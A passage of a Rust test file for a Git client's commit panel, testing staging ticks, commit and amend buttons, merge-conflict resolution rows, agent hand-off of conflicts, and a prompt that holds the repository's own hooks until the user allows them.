        let mut work = work(changes(&[("a", true)], &[]), None);
        ended(&mut work, Doing::Commit, Done::Refused(crate::review::ship::REFUSED.into(), "eslint: 1 error in a\n".into()));
        let (scene, area) = shown(work, width, theme);
        let (ask, output) = (scene.place(Action::Hand).unwrap(), scene.place(Action::Output).unwrap());
        for rect in [ask, output] {
            assert!(rect.x >= area.x + 24 && rect.x + rect.width <= area.x + area.width - 24, "{width}: {rect}");
        }
        // Beside each other as long as both have room, else one under the
        // other.
        let beside = output.y == ask.y && output.x > ask.x + ask.width;
        let under = output.x == ask.x && output.y > ask.y + ask.height;
        assert!(if width == 520 { beside } else { beside || under }, "{width}: {ask}, {output}");
    }
}

#[test]
fn a_step_the_repositorys_own_programs_stopped_leaves_no_red_line_that_outlives_them() {
    let files = files_of(&[file("a", 'M', true, false)]);
    let mut work = work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &programs_of(true))]), None);
    work.fail("This repository’s own Git hooks run programs: core.hookspath. Moonship runs none of them until you allow it in the Moonship window on a computer, in Moonship 0.29 or later: Allow, in the Changes panel.".into());
    assert!(work.trouble.is_none() && work.form.as_ref().is_none_or(|form| form.problem.is_none()));
    // The setting is gone: nothing of it is said.
    let answer = |state| Ok(Answer { state, older: false });
    work.take(Look::Here, answer(state(&[("next", "\"commit\""), ("changes", &files)])));
    let (scene, _) = shown(work, 304, &DARK);
    assert!(!scene.words.contains("run programs") && !scene.words.contains("ship banner"), "{}", scene.words);
}

/// What a seam of the panel says: the words after its place.
fn seam<'a>(words: &'a str, what: &str) -> Option<&'a str> {
    words.lines().find_map(|line| line.strip_prefix(what)?.strip_prefix(' ')?.splitn(5, ' ').nth(4))
}

#[test]
fn each_file_is_one_row_whose_tick_says_what_of_it_goes_into_the_commit() {
    let part = r#"{"path":"src/render/draw.rs","from":"","status":"M","staged":true,"unstaged":true,"added":2,"removed":2,"stagedLines":[1,1],"unstagedLines":[1,0]}"#;
    let changes = format!("[{},{part},{}]", file("README.md", 'M', true, false), file("src/render/idle.rs", 'M', false, true));
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &changes)]), None), 316, &OLED);
    let words = &scene.words;
    // One list, each file once, with its whole lines; no group of what is
    // staged, no "…" of a group, no buttons that come under the pointer.
    assert_eq!(seam(words, "ship group"), Some("CHANGES 3 | Stage All"), "{words}");
    assert_eq!(words.matches("ship group ").count(), 2, "the changes and the commits: {words}");
    assert_eq!(seam(words, "ship-file 1"), Some("M src/render/draw.rs +2 −2"), "{words}");
    assert!(!words.contains("group-more") && !words.contains("ship-stage ") && !words.contains("ship-open "), "{words}");
    // The tick: all of it, a part of it, none of it.
    let ticks: Vec<_> = (0..3).map(|at| seam(words, &format!("ship-box {at}"))).collect();
    assert_eq!(ticks, [Some("on"), Some("part"), Some("off")], "{words}");
    // A tick all of whose file is staged takes it out; the others stage it
    // whole, a part too.
    let box_of = |at: usize| scene.place(Action::Unstage(at)).or(scene.place(Action::Stage(at)));
    assert!(scene.place(Action::Unstage(0)).is_some() && scene.place(Action::Stage(1)).is_some() && scene.place(Action::Stage(2)).is_some());
    for at in 0..3 {
        let (tick, row) = (box_of(at).unwrap(), scene.place(Action::File(at)).unwrap());
        assert!(tick.x == row.x && tick.width < row.width / 4, "the tick is at the row's start: {tick} {row}");
        assert!(scene.at(f64::from(tick.x + 2), f64::from(tick.y + tick.height / 2)) != Some(On { action: Action::File(at), of: None }), "a press on the tick is the tick's");
        assert_eq!(scene.at(f64::from(row.x + row.width / 2), f64::from(row.y + row.height / 2)), Some(On { action: Action::File(at), of: None }), "a press on the row opens its diff");
    }
    // With two files staged, two files are committed.
    assert_eq!(seam(words, "ship next"), Some("Commit 2 Files"), "{words}");
    // Everything staged whole: the head takes it all out.
    let all = format!("[{},{}]", file("README.md", 'M', true, false), file("src/render/idle.rs", 'A', true, false));
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &all)]), None), 316, &OLED);
    assert_eq!(seam(&scene.words, "ship group"), Some("CHANGES 2 | Unstage All"), "{}", scene.words);
    assert!(scene.place(Action::UnstageAll).is_some() && scene.place(Action::StageAll).is_none());
}

#[test]
fn with_nothing_staged_commit_is_dim_and_says_nothing_more() {
    let files = files_of(&[file("a", 'M', false, true)]);
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files)]), None), 316, &OLED);
    assert_eq!(seam(&scene.words, "ship next"), Some("Commit off"), "{}", scene.words);
    assert!(scene.place(Action::Next).is_none() && scene.place(Action::More).is_some(), "{}", scene.words);
    assert!(seam(&scene.words, "ship reason").is_none(), "no sentence under it: {}", scene.words);
    // Staged, it is the blue step with its keys.
    let files = files_of(&[file("a", 'M', true, false)]);
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files)]), None), 316, &OLED);
    assert_eq!(seam(&scene.words, "ship next"), Some("Commit 1 File"), "{}", scene.words);
    assert!(scene.place(Action::Next).is_some());
    let keys = scene.marks.iter().any(|mark| matches!(mark, Mark::Label { text, .. } if text.as_ref() == crate::app::look::COMMAND_RETURN_KEY));
    assert!(keys, "⌘↩ is on it");
}

#[test]
fn while_the_last_commit_is_amended_the_button_says_so_and_takes_it() {
    // Pushed and clean: no step of its own; Amend from the menu.
    let mut work = work(state(&[("next", "\"none\"")]), None);
    work.form = Some(Form::amending("0123456789".into()));
    let (scene, _) = shown(work, 316, &OLED);
    assert_eq!(seam(&scene.words, "ship next"), Some("Amend Last Commit"), "{}", scene.words);
    assert!(scene.place(Action::Next).is_some(), "{}", scene.words);
}

#[test]
fn the_repositorys_own_programs_wait_in_one_notice_line_with_allow() {
    let files = files_of(&[file("a", 'M', false, true)]);
    for (width, theme) in [(240, &OLED), (316, &DARK), (520, &LIGHT)] {
        let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &programs_of(false))]), None), width, theme);
        let line = scene.words.lines().find(|line| line.starts_with("ship banner ")).unwrap();
        let place: Vec<i32> = line.split(' ').skip(2).take(4).map(|n| n.parse().unwrap()).collect();
        // One line, 34 points high at twice the size, its few words whole
        // where the panel is as wide as it is made; Allow named on it, and
        // Details….
        assert_eq!(place[3], 68, "{line}");
        assert!(width < 520 || line.ends_with(" Own Git hooks"), "{line}");
        assert_eq!((seam(&scene.words, "ship allow"), seam(&scene.words, "ship details")), (Some("Allow"), Some("Details…")));
        let allow = scene.place(Action::Allow).unwrap();
        assert!(allow.y >= place[1] && allow.y + allow.height <= place[1] + place[3], "Allow is on the line");
    }
    // A program that is no hook: the words say programs.
    let filter = format!(r#"{{"version":1,"hash":"{}","allowed":false,"file":"/orbit/.git/config","list":[{{"key":"filter.strip.clean","value":"cat","file":".git/config","moves":false,"was":null}}],"gone":[]}}"#, "cd".repeat(32));
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &filter)]), None), 520, &DARK);
    assert_eq!(seam(&scene.words, "ship banner"), Some("Own programs"), "{}", scene.words);
}

#[test]
fn a_step_the_repositorys_own_programs_stopped_says_nothing_of_them_once_they_change() {
    // Words a computer says of them that the panel does not know as its
    // own, as the proxy's: said in red until they are allowed or gone.
    let proxy = "This repository’s own setting core.gitProxy runs a program for each remote, and Git cannot be told to leave it out: Moonship reaches no remote here until you allow it in the Moonship window.";
    let answer = |state| Ok(Answer { state, older: false });
    let mut work = work(state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &programs_of(false))]), None);
    work.fail(proxy.into());
    assert!(work.trouble.is_some());
    // Read again as it was: still said.
    work.take(Look::Here, answer(state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &programs_of(false))])));
    assert!(work.trouble.is_some());
    // Allowed: no longer.
    let allowed = programs_of(false).replace(r#""allowed":false"#, r#""allowed":true"#);
    work.take(Look::Here, answer(state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &allowed)])));
    assert!(work.trouble.is_none());
}

/// A merge that stopped at conflicts, as its computer tells it: README.md
/// deleted on the other side, draw.rs changed on both, orbit.rs settled.
fn paused(done: bool) -> State {
    let files = if done {
        files_of(&[file("README.md", 'M', true, false), file("src/orbit.rs", 'M', true, false), file("src/render/draw.rs", 'M', true, false)])
    } else {
        files_of(&[file("README.md", 'U', false, true), file("src/orbit.rs", 'M', true, false), file("src/render/draw.rs", 'U', false, true)])
    };
    let (conflicts, kinds) = if done { ("[]", "[]") } else { (r#"["README.md","src/render/draw.rs"]"#, r#"["deleted-by-them","both-modified"]"#) };
    let held = format!(r#"{{"operation":"merge","onto":"origin/main","branch":"ms/retry-backoff","conflicts":{conflicts},"unresolved":{conflicts},"kinds":{kinds},"settled":[{{"path":"src/orbit.rs","took":"theirs","kind":"both-modified"}}]}}"#);
    let next = if done { "\"continue\"" } else { "\"none\"" };
    state(&[("next", next), ("branch", "\"ms/retry-backoff\""), ("changes", &files), ("paused", &held)])
}

/// A row of a file in conflict with its lines, as a computer tells them.
fn torn(path: &str, lines: &str) -> String {
    format!(r#"{{"path":"{path}","from":"","status":"U","staged":false,"unstaged":true,{lines}}}"#)
}

/// A merge that stopped at a file of every kind: a text both changed, a
/// picture both changed, one main deleted, one the branch deleted, one both
/// renamed; `b.rs` resolved by hand, `done.rs` taken as the branch had it.
/// `marked` is what a computer of before does not tell.
fn every_conflict(marked: Option<&str>) -> State {
    let none = r#""added":0,"removed":0"#;
    let files = files_of(&[
        torn("a.rs", r#""added":5,"removed":1"#), torn("b.rs", r#""added":2,"removed":0"#), torn("gone-here", r#""added":3,"removed":0"#),
        torn("gone-there", none), torn("logo.png", none), torn("renamed", none), torn("renamed-to", none), file("z.rs", 'M', true, false),
    ]);
    let kinds = r#"["both-changed","both-changed","deleted-by-us","deleted-by-them","both-changed","both-deleted","added-by-us"]"#;
    let all = r#"["a.rs","b.rs","gone-here","gone-there","logo.png","renamed","renamed-to"]"#;
    let open = all.replace(r#""b.rs","#, "");
    let settled = r#"[{"path":"done.rs","took":"ours","kind":"both-changed","undo":true},{"path":"left","took":"deleted","kind":"deleted-by-us","undo":true}]"#;
    let marked = marked.map(|marked| format!(r#","marked":{marked}"#)).unwrap_or_default();
    let held = format!(r#"{{"operation":"merge","onto":"main","branch":"topic","conflicts":{all},"unresolved":{open},"kinds":{kinds},"settled":{settled}{marked}}}"#);
    state(&[("next", "\"none\""), ("branch", "\"topic\""), ("changes", &files), ("paused", &held)])
}

#[test]
fn a_file_in_conflict_opens_itself_and_a_diff_is_offered_only_where_git_has_one() {
    let state = every_conflict(Some(r#"["a.rs"]"#));
    let told: Vec<_> = state.files.iter().map(|row| (row.path.as_str(), state.opens(row), state.differs(row))).collect();
    // One settled as the branch had it changes nothing: it stays where it
    // was, by its name.
    assert_eq!(told, [
        ("a.rs", Opens::File, true), ("b.rs", Opens::File, true), ("done.rs", Opens::File, false), ("gone-here", Opens::File, true),
        ("gone-there", Opens::File, false), ("left", Opens::Nothing, false), ("logo.png", Opens::File, false), ("renamed", Opens::Nothing, false),
        ("renamed-to", Opens::File, false), ("z.rs", Opens::Diff, true),
    ]);
    // Settled by its deletion: the diff that says so, where the branch had
    // it. In conflict with nothing paused, as after a stash: the file.
    let held = r#"{"operation":"merge","onto":"main","branch":"topic","conflicts":[],"unresolved":[],"kinds":[],"settled":[{"path":"a","took":"deleted","kind":"deleted-by-them"},{"path":"b","took":"theirs","kind":"both-changed"}]}"#;
    let state = super::tests::state(&[("changes", &files_of(&[file("a", 'D', true, false), file("b", 'M', true, false)])), ("paused", held)]);
    assert_eq!(state.files.iter().map(|row| state.opens(row)).collect::<Vec<_>>(), [Opens::Diff, Opens::File]);
    let state = super::tests::state(&[("changes", &files_of(&[torn("a", r#""added":4,"removed":0"#)]))]);
    assert_eq!((state.opens(&state.files[0]), state.differs(&state.files[0])), (Opens::File, true));
}

#[test]
fn a_conflict_resolved_by_hand_says_so_with_undo_where_its_computer_can_undo_it() {
    let (scene, _) = shown(work(every_conflict(Some(r#"["a.rs"]"#)), None), 316, &OLED);
    let words = &scene.words;
    assert_eq!((seam(words, "ship-file 1"), seam(words, "ship-unsettle 1")), (Some("U b.rs Resolved"), Some("Undo")), "{words}");
    assert!(!words.contains("ship-take 1 ") && words.contains("ship-take 0 "), "{words}");
    assert_eq!(seam(words, "ship conflicts"), Some("6 files are in conflict"), "{words}");
    // An older computer has no way back for it: the row says it alone.
    let older = every_conflict(None);
    let paused = older.paused.as_ref().unwrap();
    assert!(paused.settled("b.rs").is_some_and(|settled| !settled.undo) && paused.settled("a.rs").is_none());
    let (scene, _) = shown(work(older, None), 316, &OLED);
    let words = &scene.words;
    assert_eq!((seam(words, "ship-file 1"), seam(words, "ship-unsettle 1")), (Some("U b.rs Resolved"), None), "{words}");
}

#[test]
fn a_row_in_conflict_is_lit_while_its_file_is_in_front() {
    let shipping = Shipping { works: vec![work(every_conflict(Some("[]")), None)], front: true, ..Shipping::default() };
    let look = Seeing { area: Rect { x: 0, y: 0, width: 632, height: 1400 }, of: ID.into(), scale: 2., step: 3, now: 400, front: None, file: Some("a.rs".into()), older: None, writer: None, agent: None };
    let words = shipping.scene(&look, &OLED).words;
    let lit: Vec<_> = words.lines().filter(|line| line.starts_with("ship-file ") && line.ends_with(" front")).collect();
    assert!(lit.len() == 1 && lit[0].contains(" U a.rs "), "{words}");
    // A row that opens what changed is not: it is the diff's.
    let words = shipping.scene(&Seeing { file: Some("z.rs".into()), ..look }, &OLED).words;
    assert!(!words.contains(" front"), "{words}");
}

#[test]
fn what_is_asked_before_a_file_of_a_conflict_is_settled_is_true_of_it() {
    let asked = |state: &State, path: &str, how: &str| asked_first(state, state.paused.as_ref().unwrap(), path, how).map(|(title, line, accept)| (title, line.1, accept));
    let markers = |name: &str| Some((format!("“{name}” still has Git’s markers. Mark it as resolved?"), "The markers are committed as they are.".to_owned(), "Mark Resolved"));
    let whole = |name: &str| Some((format!("Mark “{name}” as resolved?"), "It goes in as it is in the folder.".to_owned(), "Mark Resolved"));
    let now = every_conflict(Some(r#"["a.rs"]"#));
    assert_eq!(asked(&now, "a.rs", "keep"), markers("a.rs"));
    assert_eq!(asked(&now, "logo.png", "keep"), whole("logo.png"));
    // Only one side has these, and Undo brings all of it back.
    for path in ["gone-here", "gone-there", "renamed-to"] {
        assert_eq!(asked(&now, path, "keep"), None, "{path}");
    }
    for how in ["ours", "theirs", "delete"] {
        assert_eq!(asked(&now, "a.rs", how), None, "{how}");
    }
    // Undo loses what was written by hand, and nothing of one taken whole.
    assert_eq!(asked(&now, "b.rs", "undo"), Some(("Undo the resolution of “b.rs”?".into(), "Git’s markers come back, and what was written in it to resolve the conflict is lost.".into(), "Undo Resolution")));
    assert_eq!(asked(&now, "done.rs", "undo"), None);
    // An older computer does not tell the markers: the lines do.
    let older = every_conflict(None);
    assert_eq!((asked(&older, "a.rs", "keep"), asked(&older, "logo.png", "keep")), (markers("a.rs"), whole("logo.png")));
    assert_eq!((asked(&older, "gone-there", "keep"), asked(&older, "renamed-to", "keep")), (None, whole("renamed-to")));
}

#[test]
fn a_paused_merge_says_how_much_is_left_and_hands_it_to_the_agent_in_blue() {
    let (scene, _) = shown(work(paused(false), None), 316, &OLED);
    let words = &scene.words;
    assert_eq!(seam(words, "ship paused"), Some("Merging origin/main"), "{words}");
    assert_eq!(seam(words, "ship conflicts"), Some("2 files are in conflict"), "{words}");
    assert_eq!(seam(words, "ship hand"), Some("Ask an Agent to Resolve the Conflicts"), "{words}");
    // Continue is there, dim, beside Abort.
    assert_eq!((seam(words, "ship continue"), seam(words, "ship abort")), (Some("Continue Merge off"), Some("Abort Merge")), "{words}");
    assert!(scene.place(Action::Continue).is_none() && scene.place(Action::Hand).is_some() && scene.place(Action::Abort).is_some());
    // The rows: the ways to settle each, a settled one with Undo.
    assert_eq!((seam(words, "ship-take 0 keep"), seam(words, "ship-take 0 delete")), (Some("Keep the File"), Some("Delete It")), "{words}");
    assert_eq!(seam(words, "ship-file 1"), Some("M src/orbit.rs Took origin/main"), "{words}");
    assert_eq!(seam(words, "ship-unsettle 1"), Some("Undo"), "{words}");
    // Where the sides' names leave the name no room, one menu holds them: how
    // narrow that is depends on the letters, which are not as wide everywhere.
    let (narrow, _) = shown(work(paused(false), None), 280, &OLED);
    assert_eq!(seam(&narrow.words, "ship-take 2 resolve"), Some("Resolve"), "{}", narrow.words);
    // The agent of the workspace is asked by name.
    let shipping = Shipping { works: vec![work(paused(false), None)], front: true, ..Shipping::default() };
    let area = Rect { x: 2000, y: 92, width: 632, height: 1000 };
    let look = Seeing { area, of: ID.into(), scale: 2., step: 3, now: 400, front: None, file: None, older: None, writer: None, agent: Some("Claude Code".into()) };
    let words = shipping.scene(&look, &OLED).words;
    assert_eq!(seam(&words, "ship conflicts"), Some("2 files are in conflict"), "{words}");
    assert_eq!(seam(&words, "ship hand"), Some("Ask Claude Code to Resolve the Conflicts"), "{words}");
}

/// A file's name is what one reads first. The names of the branches beside
/// it are cut before it is, down to eight signs, never so far that the two
/// would read alike, and as one in all rows: the buttons stand under each
/// other.
#[test]
fn a_file_in_conflict_keeps_its_name_while_those_of_the_branches_are_cut() {
    let row = |branch: &str, onto: &str, width: i32| {
        let files = files_of(&[file("src/a.rs", 'U', false, true), file("src/auth/session.rs", 'U', false, true)]);
        let held = format!(r#"{{"operation":"merge","onto":"{onto}","branch":"{branch}","conflicts":["src/a.rs","src/auth/session.rs"],"unresolved":["src/a.rs","src/auth/session.rs"],"kinds":["both-changed","both-changed"],"settled":[]}}"#);
        let state = state(&[("next", "\"none\""), ("branch", &format!("\"{branch}\"")), ("changes", &files), ("paused", &held)]);
        let (scene, _) = shown(work(state, None), width, &OLED);
        let named = scene.marks.iter().any(|mark| matches!(mark, Mark::Label { text, .. } if text.as_ref() == "session.rs"));
        let takes = ["ours", "theirs"].map(|how| seam(&scene.words, &format!("ship-take 0 {how}")).map(str::to_owned));
        assert_eq!(seam(&scene.words, "ship-take 0 resolve").is_some(), takes[0].is_none(), "{}", scene.words);
        // From the left, how wide, and the words.
        let of = |nth: usize| -> Vec<(&str, &str, &str, &str)> {
            let all = scene.words.lines().filter_map(|line| line.strip_prefix(&format!("ship-take {nth} "))).map(|line| line.splitn(6, ' ').collect::<Vec<_>>());
            all.map(|words| (words[0], words[1], words[3], words[5])).collect()
        };
        assert_eq!(of(0), of(1), "{}", scene.words);
        (named, takes.map(Option::unwrap_or_default))
    };
    let (mut whole, mut cut) = (false, false);
    for width in (200..=560).step_by(4) {
        let (named, takes) = row("main", "ms/fix-login", width);
        if takes[0].is_empty() {
            assert!(width < 316, "{width}");
            continue;
        }
        assert!(named || takes == ["Take main", "Take ms/fix-l…"], "{width}: {takes:?}");
        whole |= named && takes[1] == "Take ms/fix-login";
        cut |= named && takes[1].ends_with('…');
        // Two that begin alike are told apart as long as they stand there.
        let (_, alike) = row("feature/login", "feature/logout", width);
        assert!(alike[0].is_empty() || alike[0] != alike[1], "{width}: {alike:?}");
    }
    assert!(whole && cut);
    // The tip has the branch whole.
    let state = paused(false);
    assert_eq!(super::scene::taking(&state, state.paused.as_ref().unwrap(), "src/render/draw.rs", "theirs"), "Takes origin/main’s whole file; ms/retry-backoff’s changes to it are dropped");
}

#[test]
fn once_nothing_is_in_conflict_continue_is_the_blue_and_return() {
    let (scene, _) = shown(work(paused(true), None), 316, &OLED);
    let words = &scene.words;
    assert_eq!(seam(words, "ship conflicts"), Some("Nothing is in conflict"), "{words}");
    assert_eq!(seam(words, "ship continue"), Some("Continue Merge"), "{words}");
    assert!(scene.place(Action::Continue).is_some() && scene.place(Action::Hand).is_none(), "{words}");
}

#[test]
fn commit_waits_for_a_frame_of_the_new_workspace() {
    let mut shipping = Shipping { works: vec![work(state(&[]), None)], front: true, ..Shipping::default() };
    let look = Seeing { area: Rect { x: 0, y: 0, width: 600, height: 900 }, of: ID.into(), scale: 2., step: 3, now: 400,
        front: None, file: None, older: None, writer: None, agent: None };
    shipping.draw(&look, &LIGHT, &mut Vec::new());
    assert!(shipping.shown_front());
    shipping.works[0].id = "another".into();
    let _ = shipping.describe(&look, &LIGHT);
    assert!(!shipping.shown_front());
    shipping.draw(&look, &LIGHT, &mut Vec::new());
    assert!(shipping.shown_front());
}

/// A step that ended so: what its answer changed is taken in.
fn ended(work: &mut Work, what: Doing, done: Done) {
    let (tx, answer) = mpsc::channel();
    work.job = Some(Job { what: Some(what), answer, round: false });
    assert!(tx.send(done).is_ok());
    assert!(work.poll(Instant::now()));
}

fn typed(work: &mut Work, words: &str) {
    let form = work.form.as_mut().expect("the message's field");
    form.text.insert(words);
    form.edited();
}

fn read(work: &mut Work, state: State) {
    work.take(Look::Here, Ok(Answer { state, older: false }));
}

/// What the message's field holds, or what is put by for it.
fn message(work: &Work) -> Option<(bool, String)> {
    let open = work.form.as_ref().map(|form| (true, form.text.field.value.clone()));
    open.or_else(|| work.draft.as_ref().map(|draft| (false, draft.field.value.clone())))
}

fn changes(what: &[(&str, bool)], more: &[(&str, &str)]) -> State {
    let files = files_of(&what.iter().map(|(path, staged)| file(path, 'M', *staged, !staged)).collect::<Vec<_>>());
    let mut fields = vec![("next", "\"commit\""), ("changes", files.as_str())];
    fields.extend_from_slice(more);
    state(&fields)
}

fn said(work: Work) -> Option<String> {
    let (scene, _) = shown(work, 316, &OLED);
    seam(&scene.words, "ship reason").map(str::to_owned)
}

#[test]
fn what_a_hook_said_after_allow_and_commit_stays_when_the_hooks_are_read_as_allowed() {
    let mut work = work(changes(&[("a", true)], &[("programs", &programs_of(false))]), None);
    typed(&mut work, "Retry uploads");
    // Allowed and committed in one step: a hook refused.
    ended(&mut work, Doing::Commit, Done::Refused(crate::review::ship::REFUSED.into(), "eslint: 1 error in a\n".into()));
    assert!(work.clock.wants(Look::Here, Instant::now()), "it is read again at once");
    let allowed = programs_of(false).replace(r#""allowed":false"#, r#""allowed":true"#);
    read(&mut work, changes(&[("a", true)], &[("programs", &allowed)]));
    let form = work.form.as_ref().unwrap();
    assert!(form.refused.is_some() && form.text.field.value == "Retry uploads");
    assert_eq!(form.problem.as_deref(), Some("A hook stopped the commit: eslint: 1 error in a"));
    // With no field open it stands under the button, and stays there too.
    let mut clean = super::tests::work(state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &programs_of(false))]), None);
    clean.fail("The remote has newer commits. Pull first.".into());
    read(&mut clean, state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &allowed)]));
    assert!(clean.trouble.is_some());
}

#[test]
fn a_message_goes_with_its_commit_and_with_no_other_step() {
    for what in [Doing::Discard, Doing::Allow, Doing::Pull, Doing::Update, Doing::Push, Doing::Replace, Doing::Switch, Doing::Stash, Doing::Restore, Doing::Revert, Doing::Pick] {
        let mut work = work(changes(&[("a", true), ("b", false)], &[]), None);
        typed(&mut work, "Retry uploads");
        ended(&mut work, what, Done::Made(Some(Box::new(changes(&[("a", true)], &[])))));
        assert_eq!(message(&work), Some((true, "Retry uploads".into())), "{what:?}");
        // Nothing left to commit: it waits for the next change.
        ended(&mut work, what, Done::Made(Some(Box::new(changes(&[], &[])))));
        assert_eq!(message(&work), Some((false, "Retry uploads".into())), "{what:?}");
        read(&mut work, changes(&[("c", false)], &[]));
        assert_eq!(message(&work), Some((true, "Retry uploads".into())), "{what:?}");
    }
    let mut work = work(changes(&[("a", true), ("b", false)], &[]), None);
    typed(&mut work, "Retry uploads");
    ended(&mut work, Doing::Commit, Done::Made(Some(Box::new(changes(&[("b", false)], &[])))));
    assert_eq!(message(&work), Some((true, String::new())));
}

#[test]
fn a_push_that_did_not_go_after_its_commit_is_said_and_the_message_does_not_come_back() {
    let after = |left: bool| if left { changes(&[("b", false)], &[("ahead", "1")]) } else { state(&[("next", "\"push\""), ("ahead", "1")]) };
    for left in [true, false] {
        let begun = || {
            let mut work = work(if left { changes(&[("a", true), ("b", false)], &[]) } else { changes(&[("a", true)], &[]) }, None);
            typed(&mut work, "Retry uploads");
            work.open_after = true;
            work
        };
        let empty = left.then(|| (true, String::new()));
        let mut refused = begun();
        ended(&mut refused, Doing::Commit, Done::Committed(Box::new(Done::Failed("The remote has newer commits.".into())), Some(Box::new(after(left)))));
        read(&mut refused, after(left));
        assert_eq!(message(&refused), empty, "files left {left}");
        assert!(!refused.opening && !refused.open_after, "no pull request of a branch that is not there");
        assert_eq!(said(refused).as_deref(), Some("Committed, but the push did not go. The remote has newer commits."), "files left {left}");
        // Its hooks are asked for first: the message is gone by then, and
        // the pull request's form follows the push.
        let mut asks = begun();
        let plan = Plan::parse(&format!(r#"{{"version":1,"key":"{KEY}","remote":"origin","target":"main","commits":1,"hooks":true}}"#)).expect("a plan");
        ended(&mut asks, Doing::Commit, Done::Committed(Box::new(Done::Plan(plan)), Some(Box::new(after(left)))));
        assert!(asks.plan.is_some() && !asks.opening);
        read(&mut asks, after(left));
        assert_eq!(message(&asks), empty, "files left {left}");
        ended(&mut asks, Doing::Push, Done::Made(Some(Box::new(after(left)))));
        assert!(asks.opening && asks.plan.is_none());
        assert_eq!(message(&asks), empty, "files left {left}");
    }
}

#[test]
fn an_amend_is_of_the_commit_it_was_opened_on_and_gives_the_message_back() {
    let begun = || {
        let mut work = work(changes(&[("a", true)], &[]), None);
        typed(&mut work, "Retry uploads");
        work.draft = work.form.take().and_then(Form::draft);
        work.form = Some(Form::amending("0123456789".into()));
        work.form.as_mut().unwrap().text.insert("Skip idle frames");
        work
    };
    let amends = |work: &Work| work.form.as_ref().is_some_and(|form| form.amend);
    // Another step leaves it as it is.
    let mut open = begun();
    ended(&mut open, Doing::Discard, Done::Made(Some(Box::new(changes(&[("a", true)], &[])))));
    assert!(amends(&open));
    assert_eq!(message(&open), Some((true, "Skip idle frames".into())));
    // An agent committed meanwhile: its commit never gets these words.
    read(&mut open, changes(&[("a", true)], &[("head", "\"9876543210\"")]));
    assert!(!amends(&open));
    assert_eq!(message(&open), Some((true, "Retry uploads".into())));
    assert_eq!(open.notice.as_ref().map(|(words, _)| words.as_str()), Some("The last commit is another one now: the amend was closed."));
    // Made or put away, the message that waited is there again.
    let mut made = begun();
    ended(&mut made, Doing::Amend, Done::Made(Some(Box::new(changes(&[("a", true)], &[("head", "\"9876543210\"")])))));
    assert_eq!(message(&made), Some((true, "Retry uploads".into())));
    let mut shipping = Shipping { works: vec![begun()], front: true, ..Shipping::default() };
    shipping.put_away();
    assert_eq!(message(&shipping.works[0]), Some((true, "Retry uploads".into())));
}

#[test]
fn a_merge_begun_while_the_message_is_open_is_settled_in_the_panel() {
    let mut open = work(changes(&[("a", false)], &[("branch", "\"ms/retry-backoff\"")]), None);
    typed(&mut open, "Retry uploads");
    read(&mut open, paused(false));
    assert_eq!(message(&open), Some((false, "Retry uploads".into())), "it waits until the merge is done");
    let of = |scene: &Scene| scene.words.lines().filter(|line| line.starts_with("ship-take ") || line.starts_with("ship-unsettle ")).count();
    let (same, _) = shown(work(paused(false), None), 316, &OLED);
    let (scene, _) = shown(open, 316, &OLED);
    assert!(of(&scene) > 0 && of(&scene) == of(&same), "{}", scene.words);
    let mut done = work(changes(&[("a", false)], &[("branch", "\"ms/retry-backoff\"")]), None);
    read(&mut done, paused(true));
    done.fail("The commit could not be signed.".into());
    let (scene, _) = shown(done, 316, &OLED);
    assert!(scene.words.contains("The commit could not be signed."), "{}", scene.words);
}

#[test]
fn a_message_an_agent_wrote_is_committed_unread_only_where_the_commit_waited_for_it() {
    let begun = |waits: bool| {
        let mut work = work(changes(&[("a", true)], &[]), None);
        work.commit_written = waits;
        Shipping { works: vec![work], front: true, ..Shipping::default() }
    };
    let write = |shipping: &mut Shipping, words: Result<&str, &str>| {
        let connection = shipping.works[0].connection.clone();
        shipping.written(&connection, ID, words.map(str::to_owned).map_err(str::to_owned));
    };
    let mut waits = begun(true);
    write(&mut waits, Ok("Retry uploads"));
    assert!(waits.works[0].commit_go && !waits.works[0].commit_written);
    // It stopped, or wrote nothing: the next message is to be read.
    for first in [Err("It was stopped."), Ok("  ")] {
        let mut stopped = begun(true);
        write(&mut stopped, first);
        write(&mut stopped, Ok("Retry uploads"));
        assert!(!stopped.works[0].commit_go, "{first:?}");
    }
    // An amend opened while it wrote keeps its own words, and is not made.
    let mut amend = begun(true);
    amend.works[0].form = Some(Form::amending("0123456789".into()));
    write(&mut amend, Ok("Retry uploads"));
    assert!(!amend.works[0].commit_go);
    assert_eq!(message(&amend.works[0]), Some((true, String::new())));
    amend.put_away();
    assert_eq!(message(&amend.works[0]), Some((true, "Retry uploads".into())));
}

/// A form that opens after its commit and push opens once no other is
/// written on: that one is not put away for it.
#[test]
fn a_pull_request_that_is_to_open_waits_while_another_is_written() {
    let mut work = work(changes(&[("a", true)], &[]), None);
    work.opening = true;
    let mut panel = Shipping { works: vec![work], front: true, ..Shipping::default() };
    assert_eq!([true, true, false, false].map(|written| panel.take_opening(written)), [None, None, Some(ID.into()), None]);
}

/// With an amend open, the next window has what was put by for it: an amend's
/// own words are of a commit there is. What cannot be read is all someone may
/// have, and is not written over.
#[test]
fn the_words_kept_for_the_next_window_are_the_next_commits() {
    use crate::app::kept;
    let folder = std::env::temp_dir().join(format!("moonship-commit-words-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&folder);
    kept::TESTS.with(|t| *t.borrow_mut() = Some(folder.clone()));
    let one = files_of(&[file("a", 'M', true, false)]);
    let here = || work(state(&[("next", "\"commit\""), ("files", "1"), ("changes", &one)]), None);
    let next = || here().with_kept_words().draft.map(|draft| draft.field.value);
    let mut left = here();
    left.keep_words();
    assert_eq!(next(), None);
    let mut write = |words: &str| {
        let form = left.form.as_mut().unwrap();
        form.text = Editor::commit(words.into());
        form.edited();
        left.keep_words();
    };
    write("Draw less\n\nHalf a word");
    assert_eq!(next().as_deref(), Some("Draw less\n\nHalf a word"));
    left.draft = left.form.take().and_then(Form::draft);
